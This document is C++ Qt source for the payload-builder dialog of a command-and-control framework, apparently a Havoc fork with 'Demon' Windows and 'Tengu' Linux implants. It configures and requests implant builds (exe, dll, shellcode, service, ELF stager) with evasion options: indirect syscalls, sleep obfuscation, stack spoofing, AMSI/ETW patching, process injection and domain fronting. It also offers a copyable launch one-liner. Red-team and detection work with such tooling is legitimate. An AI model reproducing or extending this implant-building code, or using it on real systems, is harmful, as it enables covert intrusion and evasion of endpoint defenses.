#include <global.hpp>

#include <UserInterface/Dialogs/Payload.hpp>
#include <UserInterface/Dialogs/Listener.hpp>
#include <Mugen/Packager.hpp>
#include <Mugen/Connector.hpp>
#include <Util/ColorText.h>

#include <QIODevice>
#include <QJsonArray>
#include <QHeaderView>
#include <vector>

using namespace std;

void Payload::setupUi( QDialog* Dialog )
{
    PayloadDialog = Dialog;

    if ( PayloadDialog->objectName().isEmpty() )
        PayloadDialog->setObjectName( QString::fromUtf8( "PayloadDialog" ) );

    PayloadDialog->resize( 550, 660 );

    gridLayout_3  = new QGridLayout( PayloadDialog );
    OptionsBox    = new QGroupBox( PayloadDialog );
    gridLayout_2  = new QGridLayout( OptionsBox );
    ComboListener = new QComboBox( OptionsBox );

    horizontalSpacer   = new QSpacerItem( 40, 20, QSizePolicy::Expanding, QSizePolicy::Minimum );
    horizontalSpacer_2 = new QSpacerItem( 40, 20, QSizePolicy::Expanding, QSizePolicy::Minimum );
    horizontalSpacer_3 = new QSpacerItem( 40, 5,  QSizePolicy::Expanding, QSizePolicy::Minimum );
    horizontalSpacer_4 = new QSpacerItem( 40, 20, QSizePolicy::Expanding, QSizePolicy::Minimum );
    horizontalSpacer_5 = new QSpacerItem( 40, 20, QSizePolicy::Expanding, QSizePolicy::Minimum );
    horizontalSpacer_6 = new QSpacerItem( 40, 20, QSizePolicy::Expanding, QSizePolicy::Minimum );
    horizontalSpacer_7 = new QSpacerItem( 40, 20, QSizePolicy::Expanding, QSizePolicy::Minimum );

    gridLayout_3->setObjectName( QString::fromUtf8( "gridLayout_3" ) );
    OptionsBox->setObjectName( QString::fromUtf8( "OptionsBox" ) );
    gridLayout_2->setObjectName( QString::fromUtf8( "gridLayout_2" ) );
    ComboListener->setObjectName( QString::fromUtf8( "ComboListener" ) );

    gridLayout_2->addWidget( ComboListener, 0, 1, 1, 1 );

    LabelListener = new QLabel( OptionsBox );
    LabelListener->setObjectName( QString::fromUtf8( "LabelListener" ) );

    gridLayout_2->addWidget( LabelListener, 0, 0, 1, 1 );

    ComboFormat = new QComboBox( OptionsBox );
    ComboFormat->setObjectName( QString::fromUtf8( "ComboFormat" ) );

    gridLayout_2->addWidget( ComboFormat, 2, 1, 1, 1 );

    ComboArch = new QComboBox( OptionsBox );
    ComboArch->setObjectName( QString::fromUtf8( "ComboArch" ) );

    gridLayout_2->addWidget( ComboArch, 1, 1, 1, 1 );

    LabelArch = new QLabel( OptionsBox );
    LabelArch->setObjectName( QString::fromUtf8( "LabelArch" ) );

    gridLayout_2->addWidget( LabelArch, 1, 0, 1, 1 );

    LabelFormat = new QLabel( OptionsBox );
    LabelFormat->setObjectName( QString::fromUtf8( "LabelFormat" ) );

    gridLayout_2->addWidget( LabelFormat, 2, 0, 1, 1 );

    gridLayout_2->addItem( horizontalSpacer_3, 3, 1, 1, 1 );

    TreeConfig = new QTreeWidget( OptionsBox );
    TreeConfig->headerItem()->setText( 0, "Config" );
    TreeConfig->headerItem()->setText( 1, "Value" );
    TreeConfig->header()->resizeSection( 0, 155 );

    gridLayout_2->addWidget( TreeConfig, 4, 0, 1, 2 );
    gridLayout_3->addWidget( OptionsBox, 1, 0, 1, 8 );

    gridLayout_3->addItem( horizontalSpacer_5, 4, 4, 1, 1 );
    gridLayout_3->addItem( horizontalSpacer_2, 4, 6, 1, 1 );

    ButtonGenerate = new QPushButton( PayloadDialog );
    ButtonGenerate->setObjectName( QString::fromUtf8( "ButtonGenerate" ) );

    gridLayout_3->addWidget( ButtonGenerate, 4, 3, 1, 1 );

    gridLayout_3->addItem( horizontalSpacer_6, 4, 1, 1, 1 );
    gridLayout_3->addItem( horizontalSpacer,   4, 0, 1, 1 );
    gridLayout_3->addItem( horizontalSpacer_4, 4, 2, 1, 1 );

    LabelAgentType = new QLabel( PayloadDialog );
    LabelAgentType->setObjectName( QString::fromUtf8( "LabelAgentType" ) );

    gridLayout_3->addWidget( LabelAgentType, 0, 0, 1, 1 );

    BuildConsoleBox = new QGroupBox( PayloadDialog );
    BuildConsoleBox->setObjectName( QString::fromUtf8( "BuildConsoleBox" ) );
    gridLayout = new QGridLayout( BuildConsoleBox );
    gridLayout->setSpacing( 3 );
    gridLayout->setObjectName( QString::fromUtf8( "gridLayout" ) );
    gridLayout->setContentsMargins( 3, 3, 3, 3 );

    ConsoleText = new QTextEdit( BuildConsoleBox );
    ConsoleText->setObjectName( QString::fromUtf8( "ConsoleText" ) );
    ConsoleText->setReadOnly( true );

    gridLayout->addWidget( ConsoleText, 0, 0, 1, 1 );

    // ── One-liner row ─────────────────────────────────────────────────────
    auto* onelineRow    = new QWidget( PayloadDialog );
    auto* onelineLayout = new QHBoxLayout( onelineRow );
    onelineLayout->setContentsMargins( 0, 2, 0, 2 );
    onelineLayout->setSpacing( 4 );

    auto* onelineLabel = new QLabel( "One-liner:", onelineRow );
    onelineLabel->setStyleSheet( "color:#aaaaaa; font-size:11px;" );

    OnelineEdit = new QLineEdit( onelineRow );
    OnelineEdit->setReadOnly( true );
    OnelineEdit->setStyleSheet(
        "QLineEdit { background:#0d0d18; color:#f0f0ee; border:1px solid #2a2a3f;"
        " border-radius:3px; padding:0 6px; font-family:monospace; font-size:11px; }" );
    OnelineEdit->setPlaceholderText( "select a listener and format" );

    CopyButton = new QPushButton( "Copy", onelineRow );
    CopyButton->setFixedWidth( 52 );
    CopyButton->setStyleSheet(
        "QPushButton { background:#1a1a27; color:#f0f0ee; border:1px solid #2a2a3f;"
        " border-radius:3px; font-size:11px; padding:2px 8px; }"
        "QPushButton:hover { border-color:#ff6b9d; color:#ff6b9d; }"
        "QPushButton:pressed { background:#ff6b9d22; }" );
    connect( CopyButton, &QPushButton::clicked, this, [this]() {
        if ( !OnelineEdit->text().isEmpty() )
            QApplication::clipboard()->setText( OnelineEdit->text() );
    } );

    onelineLayout->addWidget( onelineLabel );
    onelineLayout->addWidget( OnelineEdit );
    onelineLayout->addWidget( CopyButton );

    gridLayout_3->addWidget( onelineRow,      2, 0, 1, 8 );
    gridLayout_3->addWidget( BuildConsoleBox, 3, 0, 1, 8 );

    gridLayout_3->addItem( horizontalSpacer_7, 4, 5, 1, 1 );

    ComboAgentType = new QComboBox( PayloadDialog );
    ComboAgentType->setObjectName( QString::fromUtf8( "ComboAgentType" ) );

    gridLayout_3->addWidget( ComboAgentType, 0, 1, 1, 7 );

    retranslateUi(  );

    connect( ButtonGenerate, &QPushButton::clicked, this, &Payload::buttonGenerate );
    connect( ComboAgentType, &QComboBox::currentTextChanged, this, &Payload::CtxAgentPayloadChange );
    connect( ComboFormat, &QComboBox::currentTextChanged, this, [this]( const QString& text ){
        if ( ComboAgentType->currentText().compare( "Demon" ) == 0 )
            DefaultConfig();
        else if ( ComboAgentType->currentText().compare( "Tengu" ) == 0 )
            TenguDefaultConfig();
        updateOneliner();
    } );

    connect( ComboAgentType,  &QComboBox::currentTextChanged, this, [this]( const QString& ) { updateOneliner(); } );
    connect( ComboListener,   &QComboBox::currentTextChanged, this, [this]( const QString& ) {
        prefillHostHeaderFromListener();
        updateOneliner();
    } );
    connect( ComboArch,       &QComboBox::currentTextChanged, this, [this]( const QString& ) { updateOneliner(); } );

    QMetaObject::connectSlotsByName( PayloadDialog );
}

auto Payload::retranslateUi() -> void
{
    PayloadDialog->setStyleSheet( FileRead( ":/stylesheets/Dialogs/BasicDialog" ) );

    PayloadDialog->setWindowTitle( QCoreApplication::translate( "PayloadDialog", "Payload", nullptr ) );
    OptionsBox->setTitle( QCoreApplication::translate( "PayloadDialog", "Options", nullptr ) );

    if ( MugenX::Teamserver.Listeners.size() > 0 )
    {
        ComboListener->setDisabled( false );
        for ( auto& Listener : MugenX::Teamserver.Listeners )
        {
            if ( Listener.Status.compare( "Offline" ) != 0 )
                ComboListener->addItem( Listener.Name.c_str() );
        }
    }
    else
    {
        ComboListener->addItem( "[ Empty ]" );
        ComboListener->setDisabled( true );
    }


    LabelListener->setText( QCoreApplication::translate( "PayloadDialog", "Listener:   ", nullptr ) );

    DefaultConfig();

    ComboFormat->addItem( "Windows Exe" );
    ComboFormat->addItem( "Windows Dll" );
    ComboFormat->addItem( "Windows Shellcode" );

    ComboArch->addItem( "x64" );
    ComboArch->addItem( "x86" );

    ComboAgentType->addItem( "Demon" );
    ComboAgentType->addItem( "Tengu" );

    for ( auto& Agents : MugenX::Teamserver.ServiceAgents )
        ComboAgentType->addItem( Agents.Name );

    LabelArch->setText( QCoreApplication::translate( "PayloadDialog", "Arch", nullptr ) );
    LabelFormat->setText( QCoreApplication::translate( "PayloadDialog", "Format", nullptr ) );
    ButtonGenerate->setText( QCoreApplication::translate( "PayloadDialog", "Generate", nullptr ) );
    ButtonGenerate->setStyleSheet(
        "padding-top: 5px;"
        "padding-bottom: 5px;"
        "padding-left: 10px;"
        "padding-right: 10px;"
    );
    LabelAgentType->setText( QCoreApplication::translate( "PayloadDialog", "Agent:", nullptr ) );
    BuildConsoleBox->setTitle( QCoreApplication::translate( "PayloadDialog", "Building Console", nullptr ) );
    BuildConsoleBox->setStyleSheet(
      "border: 1px solid #111118;"
    );
}

void Payload::buttonGenerate()
{
    if ( MugenX::Teamserver.Listeners.size() == 0 )
    {
        auto messageBox = QMessageBox(  );

        messageBox.setWindowTitle( "Payload Generator Error" );
        messageBox.setText( "No Listener specified/available" );
        messageBox.setIcon( QMessageBox::Critical );
        messageBox.setStyleSheet( FileRead( ":/stylesheets/MessageBox" ) );
        messageBox.setMaximumSize( QSize(500, 500 ) );
        messageBox.exec();

        return;
    }
    else
    {
        for ( auto& listener : MugenX::Teamserver.Listeners )
        {
            if ( ComboListener->currentText().toStdString() == listener.Name )
            {
                if ( listener.Status.compare( "Offline" ) == 0 )
                {
                    MessageBox( "Payload Generator Error", "Selected listener is offline", QMessageBox::Critical );
                    return;
                }
            }
        }
    }

    ConsoleText->clear();

    auto Config  = GetConfigAsJson().toJson().toStdString();
    auto Package = new Util::Packager::Package;

    auto Head = Util::Packager::Head_t {
            .Event   = Util::Packager::Gate::Type,
            .User    = MugenX::Teamserver.User.toStdString(),
            .Time    = CurrentTime().toStdString(),
            .OneTime = "true",
    };

    auto Body = Util::Packager::Body_t {
            .SubEvent = Util::Packager::Gate::Stageless,
            .Info = {
                { "AgentType", this->ComboAgentType->currentText().toStdString() },
                { "Listener",  this->ComboListener->currentText().toStdString() },
                { "Arch",      this->ComboArch->currentText().toStdString() },
                { "Format",    this->ComboFormat->currentText().toStdString() },
                { "Config",    Config },
            },
    };

    Package->Head = Head;
    Package->Body = Body;
    MugenX::GateGUI = true;

    MugenX::Connector->SendPackage( Package );
}

auto Payload::ReceivedImplantAndSave( QString FileName, QByteArray ImplantArray ) -> void
{
    auto savePath = ThemedSaveFileDialog( "Save Payload", FileName );
    if ( savePath.isEmpty() )
        return;

    auto file       = QFile( savePath );
    auto messageBox = QMessageBox();

    if ( file.open( QIODevice::WriteOnly | QIODevice::Truncate ) ) {
        file.write( ImplantArray );
    } else {
        spdlog::error( "Couldn't write to file {}", savePath.toStdString() );
    }

    file.close();

    messageBox.setWindowTitle( "Payload Generator" );
    messageBox.setText( "Payload saved under: " + savePath );
    messageBox.setIcon( QMessageBox::Information );
    messageBox.setStyleSheet( FileRead( ":/stylesheets/MessageBox" ) );
    messageBox.setMaximumSize( QSize(500, 500 ) );
    messageBox.exec();

    PayloadDialog->done( 0 );
}

auto Payload::addConsoleLog( QString MsgType, QString Message ) -> void
{
    Message = Message.replace( "\n", "<br>" );

    if ( MsgType.compare( "Good" ) == 0 )
    {
        ConsoleText->append( Util::ColorText::Green( "[+] " ) + Message );
    }
    else if ( MsgType.compare( "Info" ) == 0 )
    {
        ConsoleText->append( Util::ColorText::Cyan( "[*] " ) + Message );
    }
    else if ( MsgType.compare( "Error" ) == 0 )
    {
        ConsoleText->append( Util::ColorText::Red( "[-] " ) + Message );
    }
    else if ( MsgType.compare( "Warning" ) == 0 || MsgType.compare( "Warn" ) == 0 )
    {
        ConsoleText->append( Util::ColorText::Yellow( "[!] " ) + Message );
    }
    else
    {
        ConsoleText->append( Util::ColorText::Yellow( "[^] " ) + Message );
    }
}

auto Payload::CtxAgentPayloadChange( const QString& AgentType ) -> void
{
    if ( ! Closed )
    {
        for ( auto& Agent : MugenX::Teamserver.ServiceAgents )
        {
            if ( AgentType.compare( Agent.Name ) == 0 )
            {
                ComboFormat->clear();
                ComboArch->clear();

                AddConfigFromJson( Agent.BuildingConfig );

                for ( const auto& Arch : Agent.Arch )
                    ComboArch->addItem( Arch );

                for ( const auto& Format : Agent.Formats )
                    ComboFormat->addItem( Format.Name );

                return;
            }
        }

        if ( AgentType.compare( "Demon" ) == 0 )
        {
            // If agent not found means it's the default Demon
            DefaultConfig();

            ComboFormat->clear();
            ComboFormat->addItem( "Windows Exe" );
            ComboFormat->addItem( "Windows Dll" );
            ComboFormat->addItem( "Windows Shellcode" );
            ComboFormat->addItem( "Windows Service Exe" );

            ComboArch->clear();
            ComboArch->addItem( "x64" );
            ComboArch->addItem( "x86" );
        }
        else if ( AgentType.compare( "Tengu" ) == 0 )
        {
            TenguDefaultConfig();

            ComboFormat->clear();
            ComboFormat->addItem( "Linux ELF" );
            ComboFormat->addItem( "Linux Stager" );

            ComboArch->clear();
            ComboArch->addItem( "x64" );
        }
    }
}

auto Payload::Clear() -> void
{
    Closed = true;

    ComboAgentType->setCurrentIndex( 0 );
    ComboListener->setCurrentIndex( 0 );
    ComboFormat->setCurrentIndex( 0 );
    ComboArch->setCurrentIndex( 0 );

    ConsoleText->clear();
}

auto Payload::AddConfigFromJson( QJsonDocument Config ) -> void
{
    auto Object = Config.object();

    TreeConfig->clear();

    for ( const auto& Key : Object.keys() )
    {
        auto KeyValue   = Object[ Key ];
        auto TreeItem   = new QTreeWidgetItem( TreeConfig );
        auto ObjectItem = ( QWidget* ) nullptr;

        TreeItem->setText( 0, Key );
        TreeItem->setFlags( Qt::NoItemFlags );

        if ( KeyValue.isBool() )
        {
            ObjectItem = new QCheckBox;
            ObjectItem->setObjectName( "bool" );
            ( ( QCheckBox* ) ObjectItem )->setChecked( KeyValue.toBool() );

            auto p = ObjectItem->palette();
            p.setColor( QPalette::Window, Qt::gray );
            ObjectItem->setPalette( p );

            TreeConfig->setItemWidget( TreeItem, 1, ObjectItem );
        }
        else if ( KeyValue.isString() )
        {
            ObjectItem = new QLineEdit;
            ObjectItem->setObjectName( "text" );
            ( ( QLineEdit* ) ObjectItem )->setText( KeyValue.toString() );

            TreeConfig->setItemWidget( TreeItem, 1, ObjectItem );
        }
        else if ( KeyValue.isArray() )
        {
            auto List = QStringList();

            ObjectItem = new QComboBox;
            ObjectItem->setObjectName( "list" );

            for ( auto item : KeyValue.toArray() )
                List << item.toString();

            ( ( QComboBox* ) ObjectItem )->addItems( List );

            TreeConfig->setItemWidget( TreeItem, 1, ObjectItem );
        }
        else if ( KeyValue.isObject() )
        {
            auto SubObject = KeyValue.toObject();

            for ( const auto& SubKey : SubObject.keys() )
            {
                auto SubKeyValue   = SubObject[ SubKey ];
                auto TreeChildItem = new QTreeWidgetItem( TreeItem );

                TreeChildItem->setText( 0, SubKey );

                if ( SubKeyValue.isBool() )
                {
                    ObjectItem = new QCheckBox;
                    ObjectItem->setObjectName( "bool" );
                    ( ( QCheckBox* ) ObjectItem )->setChecked( SubKeyValue.toBool() );

                    auto p = ObjectItem->palette();
                    p.setColor( QPalette::Window, Qt::gray );
                    ObjectItem->setPalette( p );

                    TreeConfig->setItemWidget( TreeChildItem, 1, ObjectItem );
                }
                else if ( SubKeyValue.isString() )
                {
                    ObjectItem = new QLineEdit;
                    ObjectItem->setObjectName( "text" );
                    ( ( QLineEdit* ) ObjectItem )->setText( SubKeyValue.toString() );

                    TreeConfig->setItemWidget( TreeChildItem, 1, ObjectItem );
                }
                else if ( SubKeyValue.isArray() )
                {
                    auto List = QStringList();

                    ObjectItem = new QComboBox;
                    ObjectItem->setObjectName( "list" );

                    for ( auto item : SubKeyValue.toArray() )
                        List << item.toString();

                    ( ( QComboBox* ) ObjectItem )->addItems( List );

                    TreeConfig->setItemWidget( TreeChildItem, 1, ObjectItem );
                }
            }
        }
    }

}

auto Payload::DefaultConfig() -> void
{
    TreeConfig->clear();

    auto Format                  = ComboFormat->currentText();
    auto DemonConfig             = MugenX::Teamserver.DemonConfig;
    auto ConfigSleep             = new QTreeWidgetItem( TreeConfig );
    auto ConfigJitter            = new QTreeWidgetItem( TreeConfig );
    auto ConfigHostHeader        = new QTreeWidgetItem( TreeConfig );
    auto ConfigServiceName       = ( QTreeWidgetItem* ) nullptr;
    auto ConfigServiceNameInput  = ( QLineEdit* ) nullptr;

    if ( Format.compare( "Windows Service Exe" ) == 0 ) {
        ConfigServiceName       = new QTreeWidgetItem( TreeConfig );
        ConfigServiceNameInput  = new QLineEdit( "DemonSvc" );
    }

    auto ConfigIndirectSyscalls  = new QTreeWidgetItem( TreeConfig );
    auto ConfigSleepStackSpoof   = new QTreeWidgetItem( TreeConfig );
    auto ConfigSleepObfTechnique = new QTreeWidgetItem( TreeConfig );
    auto ConfigSleepJmpBypass    = new QTreeWidgetItem( TreeConfig );
    auto ConfigProxyLoading      = new QTreeWidgetItem( TreeConfig );
    auto ConfigAmsiEtwPatch      = new QTreeWidgetItem( TreeConfig );
    auto ConfigInjection         = new QTreeWidgetItem( TreeConfig );
    auto ConfigInjectionAlloc    = new QTreeWidgetItem( ConfigInjection );
    auto ConfigInjectionExecute  = new QTreeWidgetItem( ConfigInjection );
    auto ConfigInjectionSpawn64  = new QTreeWidgetItem( ConfigInjection );
    auto ConfigInjectionSpawn32  = new QTreeWidgetItem( ConfigInjection );
    auto ConfigArtifactTemplate  = ( QTreeWidgetItem* ) nullptr;
    auto ArtifactTemplateCombo   = ( QComboBox* ) nullptr;
    auto ConfigCrystalPalace     = ( QTreeWidgetItem* ) nullptr;
    auto CrystalPalaceCheck      = ( QCheckBox* ) nullptr;

    if ( Format.compare( "Windows Shellcode" ) == 0 ) {
        ConfigCrystalPalace = new QTreeWidgetItem( TreeConfig );
        CrystalPalaceCheck  = new QCheckBox( "Use Crystal-Havoc workflow" );
        ConfigArtifactTemplate = new QTreeWidgetItem( TreeConfig );
        ArtifactTemplateCombo  = new QComboBox;
        ArtifactTemplateCombo->addItems( QStringList() << "default" << "kayn" << "mugen-inject" );
        ArtifactTemplateCombo->setEditable( true );
        if ( ArtifactTemplateCombo->lineEdit() )
            ArtifactTemplateCombo->lineEdit()->setPlaceholderText( "stub name → payloads/ArtifactKit/<name>.x64.bin" );
    }

    auto Jitter = DemonConfig[ "Jitter" ].toInt();
    if ( Jitter < 0 || Jitter > 100 ) {
        Jitter = 0;
    }

    auto SleepObfTechnique       = new QComboBox;
    auto SleepObfJmpBypass       = new QComboBox;
    auto SleepObfSpoofAddress    = new QLineEdit;
    auto ConfigSleepLineEdit      = new QLineEdit( QString::number( DemonConfig[ "Sleep" ].toInt() ) );
    auto ConfigJitterLineEdit     = new QLineEdit( QString::number( Jitter ) );
    auto ConfigHostHeaderLineEdit = new QLineEdit( "" );
    auto ConfigIndSyscallCheck    = new QCheckBox;
    auto ConfigInjectAlloc       = new QComboBox;
    auto ConfigInjectExecute     = new QComboBox;
    auto ConfigStackSpoof        = new QCheckBox;
    auto ProxyLoading            = new QComboBox;
    auto AmsiEtwPatch            = new QComboBox;
    auto ConfigSpawn64LineEdit   = new QLineEdit( DemonConfig[ "ProcessInjection" ].toObject()[ "Spawn64" ].toString() );
    auto ConfigSpawn32LineEdit   = new QLineEdit( DemonConfig[ "ProcessInjection" ].toObject()[ "Spawn32" ].toString() );
    auto DefaultIndSyscallCheck  = DemonConfig[ "IndirectSyscall" ].toBool();
    auto DefaultStackDuplication = DemonConfig[ "StackDuplication" ].toBool();
    auto DefaultSleepTechnique   = DemonConfig[ "SleepTechnique" ].toString();
    auto DefaultProxyLoading     = DemonConfig[ "ProxyLoading" ].toString();
    auto DefaultAmsiEtwPatching  = DemonConfig[ "AmsiEtwPatching" ].toString();

    ConfigHostHeaderLineEdit->setPlaceholderText( "CDN hostname for domain fronting (blank = listener Host header)" );

    ConfigSleep->setFlags( Qt::NoItemFlags );
    ConfigJitter->setFlags( Qt::NoItemFlags );
    ConfigHostHeader->setFlags( Qt::NoItemFlags );
    if ( Format.compare( "Windows Service Exe" ) == 0 )
    {
        ConfigServiceName->setFlags( Qt::NoItemFlags );
        ConfigServiceNameInput->setObjectName( "ConfigItem" );
    }

    ConfigIndirectSyscalls->setFlags( Qt::NoItemFlags );
    ConfigInjection->setFlags( Qt::NoItemFlags );
    ConfigProxyLoading->setFlags( Qt::NoItemFlags );
    ConfigAmsiEtwPatch->setFlags( Qt::NoItemFlags );
    ConfigSleepObfTechnique->setFlags( Qt::NoItemFlags );
    ConfigSleepJmpBypass->setFlags( Qt::NoItemFlags );
    ConfigSleepStackSpoof->setFlags( Qt::NoItemFlags );
    ConfigInjectionSpawn64->setFlags( Qt::NoItemFlags );
    ConfigInjectionSpawn32->setFlags( Qt::NoItemFlags );

    ConfigSleepLineEdit->setObjectName( "ConfigItem" );
    ConfigJitterLineEdit->setObjectName( "ConfigItem" );
    ConfigHostHeaderLineEdit->setObjectName( "ConfigItem" );
    ConfigIndSyscallCheck->setObjectName( "ConfigItem" );
    ConfigStackSpoof->setObjectName( "ConfigItem" );
    ConfigInjectAlloc->setObjectName( "ConfigItem" );
    ConfigInjectExecute->setObjectName( "ConfigItem" );
    ConfigSpawn64LineEdit->setObjectName( "ConfigItem" );
    ConfigSpawn32LineEdit->setObjectName( "ConfigItem" );
    SleepObfTechnique->setObjectName( "ConfigItem" );
    SleepObfJmpBypass->setObjectName( "ConfigItem" );
    SleepObfSpoofAddress->setObjectName( "ConfigItem" );
    ProxyLoading->setObjectName( "ConfigItem" );
    AmsiEtwPatch->setObjectName( "ConfigItem" );
    if ( ArtifactTemplateCombo )
        ArtifactTemplateCombo->setObjectName( "ConfigItem" );
    if ( CrystalPalaceCheck )
        CrystalPalaceCheck->setObjectName( "ConfigItem" );

    ConfigIndSyscallCheck->setChecked( DefaultIndSyscallCheck );
    ConfigStackSpoof->setChecked( DefaultStackDuplication );

    SleepObfJmpBypass->addItems( QStringList() << "None" << "jmp rax" << "jmp rbx" );
    ConfigInjectAlloc->addItems( QStringList() << "Win32" << "Native/Syscall" );
    ConfigInjectExecute->addItems( QStringList() << "Win32" << "Native/Syscall" );
    SleepObfTechnique->addItems( QStringList() << "WaitForSingleObjectEx" << "Foliage" << "Ekko" << "Cronos" << "Zilean" );
    ProxyLoading->addItems( QStringList() << "None (LdrLoadDll)" << "RtlRegisterWait" << "RtlCreateTimer" << "RtlQueueWorkItem" );
    AmsiEtwPatch->addItems( QStringList() << "None" << "Hardware breakpoints" );

    ConfigInjectAlloc->setCurrentIndex( 1 );
    ConfigInjectExecute->setCurrentIndex( 1 );

    SleepObfTechnique->setCurrentIndex( 0 );
    if ( DefaultSleepTechnique == "WaitForSingleObjectEx" )
        SleepObfTechnique->setCurrentIndex( 0 );
    else if ( DefaultSleepTechnique == "Foliage" )
        SleepObfTechnique->setCurrentIndex( 1 );
    else if ( DefaultSleepTechnique == "Ekko" )
        SleepObfTechnique->setCurrentIndex( 2 );
    else if ( DefaultSleepTechnique == "Cronos" )
        SleepObfTechnique->setCurrentIndex( 3 );
    else if ( DefaultSleepTechnique == "Zilean" )
        SleepObfTechnique->setCurrentIndex( 4 );

    ProxyLoading->setCurrentIndex( 0 );
    if ( DefaultProxyLoading == "None" )
        ProxyLoading->setCurrentIndex( 0 );
    else if ( DefaultProxyLoading == "RtlRegisterWait" )
        ProxyLoading->setCurrentIndex( 1 );
    else if ( DefaultProxyLoading == "RtlCreateTimer" )
        ProxyLoading->setCurrentIndex( 2 );
    else if ( DefaultProxyLoading == "RtlQueueWorkItem" )
        ProxyLoading->setCurrentIndex( 3 );

    AmsiEtwPatch->setCurrentIndex( 1 );
    if ( DefaultAmsiEtwPatching == "None" )
        AmsiEtwPatch->setCurrentIndex( 0 );
    else if ( DefaultAmsiEtwPatching == "Hardware breakpoints" )
        AmsiEtwPatch->setCurrentIndex( 1 );

    TreeConfig->setItemWidget( ConfigSleep, 1, ConfigSleepLineEdit );
    TreeConfig->setItemWidget( ConfigJitter, 1, ConfigJitterLineEdit );
    TreeConfig->setItemWidget( ConfigHostHeader, 1, ConfigHostHeaderLineEdit );
    if ( Format.compare( "Windows Service Exe" ) == 0 ) {
        TreeConfig->setItemWidget( ConfigServiceName,  1, ConfigServiceNameInput );
    }
    TreeConfig->setItemWidget( ConfigIndirectSyscalls, 1, ConfigIndSyscallCheck );
    TreeConfig->setItemWidget( ConfigSleepObfTechnique,1, SleepObfTechnique );
    TreeConfig->setItemWidget( ConfigSleepJmpBypass,   1, SleepObfJmpBypass );
    TreeConfig->setItemWidget( ConfigSleepStackSpoof,  1, ConfigStackSpoof );
    TreeConfig->setItemWidget( ConfigProxyLoading,     1, ProxyLoading );
    TreeConfig->setItemWidget( ConfigAmsiEtwPatch,     1, AmsiEtwPatch );

    TreeConfig->setItemWidget( ConfigInjectionAlloc,   1, ConfigInjectAlloc );
    TreeConfig->setItemWidget( ConfigInjectionExecute, 1, ConfigInjectExecute );
    TreeConfig->setItemWidget( ConfigInjectionSpawn64, 1, ConfigSpawn64LineEdit );
    TreeConfig->setItemWidget( ConfigInjectionSpawn32, 1, ConfigSpawn32LineEdit );
    if ( ConfigArtifactTemplate && ArtifactTemplateCombo ) {
        ConfigArtifactTemplate->setFlags( Qt::NoItemFlags );
        TreeConfig->setItemWidget( ConfigArtifactTemplate, 1, ArtifactTemplateCombo );
        ConfigArtifactTemplate->setText( 0, "ArtifactTemplate" );
    }
    if ( ConfigCrystalPalace && CrystalPalaceCheck ) {
        ConfigCrystalPalace->setFlags( Qt::NoItemFlags );
        TreeConfig->setItemWidget( ConfigCrystalPalace, 1, CrystalPalaceCheck );
        ConfigCrystalPalace->setText( 0, "CrystalPalace" );
        QObject::connect( CrystalPalaceCheck, &QCheckBox::toggled, [ConfigIndSyscallCheck, ConfigStackSpoof]( bool on ) {
            if ( on ) {
                ConfigIndSyscallCheck->setChecked( false );
                ConfigStackSpoof->setChecked( false );
                ConfigIndSyscallCheck->setEnabled( false );
                ConfigStackSpoof->setEnabled( false );
            } else {
                ConfigIndSyscallCheck->setEnabled( true );
                ConfigStackSpoof->setEnabled( true );
            }
        } );
    }

    ConfigSleep->setText( 0, "Sleep" );
    ConfigJitter->setText( 0, "Jitter" );
    ConfigHostHeader->setText( 0, "HostHeader" );

    if ( Format.compare( "Windows Service Exe" ) == 0 ) {
        ConfigServiceName->setText( 0, "Service Name" );
    }

    ConfigIndirectSyscalls->setText(  0, "Indirect Syscall" );
    ConfigSleepObfTechnique->setText( 0, "Sleep Technique" );
    ConfigSleepJmpBypass->setText( 0, "Sleep Jmp Gadget" );
    ConfigSleepStackSpoof->setText( 0, "Stack Duplication" );
    ConfigProxyLoading->setText( 0, "Proxy Loading" );
    ConfigAmsiEtwPatch->setText( 0, "Amsi/Etw Patch" );

    ConfigInjection->setText( 0, "Injection" );
    ConfigInjection->setExpanded( true );
    ConfigInjection->addChild( ConfigInjectionSpawn64 );
    ConfigInjection->addChild( ConfigInjectionSpawn32 );

    ConfigInjectionAlloc->setText( 0, "Alloc" );
    ConfigInjectionExecute->setText( 0, "Execute" );
    ConfigInjectionSpawn64->setText( 0, "Spawn64" );
    ConfigInjectionSpawn32->setText( 0, "Spawn32" );

    prefillHostHeaderFromListener();
}

auto Payload::TenguDefaultConfig() -> void
{
    TreeConfig->clear();

    auto DemonConfig = MugenX::Teamserver.DemonConfig;

    auto ConfigSleep        = new QTreeWidgetItem( TreeConfig );
    auto ConfigJitter       = new QTreeWidgetItem( TreeConfig );
    auto ConfigUserAgent    = new QTreeWidgetItem( TreeConfig );
    auto ConfigHostHeader   = new QTreeWidgetItem( TreeConfig );
    auto ConfigStagerURI    = new QTreeWidgetItem( TreeConfig );
    auto ConfigKillDate     = new QTreeWidgetItem( TreeConfig );
    auto ConfigWorkingHours = new QTreeWidgetItem( TreeConfig );
    auto ConfigProxyHost    = new QTreeWidgetItem( TreeConfig );
    auto ConfigProxyPort    = new QTreeWidgetItem( TreeConfig );
    auto ConfigProxyType    = new QTreeWidgetItem( TreeConfig );
    auto ConfigProxyUser    = new QTreeWidgetItem( TreeConfig );
    auto ConfigProxyPass    = new QTreeWidgetItem( TreeConfig );

    auto ConfigSleepLineEdit        = new QLineEdit( QString::number( DemonConfig[ "Sleep" ].toInt() ) );
    auto ConfigJitterLineEdit       = new QLineEdit( QString::number( DemonConfig[ "Jitter" ].toInt() ) );
    auto ConfigUserAgentLineEdit    = new QLineEdit( "Mozilla/5.0" );
    auto ConfigHostHeaderLineEdit   = new QLineEdit( "" );
    auto ConfigStagerURILineEdit    = new QLineEdit( "/tengu.elf" );
    auto ConfigKillDateLineEdit     = new QLineEdit( "" );
    auto ConfigWorkingHoursLineEdit = new QLineEdit( "" );
    auto ConfigProxyHostLineEdit    = new QLineEdit( "" );
    auto ConfigProxyPortLineEdit    = new QLineEdit( "" );
    auto ConfigProxyTypeCombo       = new QComboBox();
    auto ConfigProxyUserLineEdit    = new QLineEdit( "" );
    auto ConfigProxyPassLineEdit    = new QLineEdit( "" );

    ConfigHostHeaderLineEdit->setPlaceholderText( "CDN hostname for domain fronting (blank = listener Host header)" );
    ConfigStagerURILineEdit->setPlaceholderText( "HTTP GET path where the full Tengu ELF is hosted" );
    ConfigKillDateLineEdit->setPlaceholderText( "YYYY-MM-DD (leave blank to disable)" );
    ConfigWorkingHoursLineEdit->setPlaceholderText( "e.g. 8:00-18:00 (leave blank to disable)" );
